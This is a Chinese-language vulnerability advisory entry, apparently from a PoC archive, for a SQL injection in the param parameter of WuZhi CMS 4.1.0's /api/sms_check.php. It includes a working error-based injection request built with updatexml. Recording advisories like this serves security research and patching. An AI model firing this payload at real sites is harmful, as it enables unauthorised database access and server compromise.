---
title: 五指CMS系统sms_check.php文件param参数-SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 五指CMS
published: '2021-01-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-1714.html
biupoc_url: https://poc.biu.life/ti/qDLtezM-cHvEm-14oNHZyL0LHOdNPdnu-JiiH_NCdeUCZO4XMuueDSFC-M3nkrl4k-4p1zegr-dVkemGI9tAHyI36Y20clnZ-bocyyywWVmyaQ
references:
- https://www.ddpoc.com/DVB-2021-1714.html
---

# 五指CMS系统sms_check.php文件param参数-SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qDLtezM-cHvEm-14oNHZyL0LHOdNPdnu-JiiH_NCdeUCZO4XMuueDSFC-M3nkrl4k-4p1zegr-dVkemGI9tAHyI36Y20clnZ-bocyyywWVmyaQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：五指CMS
- **收录日期**：2021-01-19
- **PoC 状态**：Public

## 描述

【漏洞对象】五指CMS系统 【涉及版本】4.1.0 【漏洞描述】五指CMS系统的/api/sms_check.php文件param参数存在sql注入，可造成信息数据泄露，攻击者可利用该漏洞执行SQL指令，甚至入侵服务器。

## PoC

```http
GET /api/sms_check.php?param=1%27%20and%20updatexml(1,concat(0x7e,(SELECT%20md5(999999999)),0x7e),1)--%20 HTTP/1.1
```

独立文件：[`pocs/2021/2021_五指cms系统sms-check-php文件param参数-sql注入.http`](../../pocs/2021/2021_五指cms系统sms-check-php文件param参数-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-1714.html
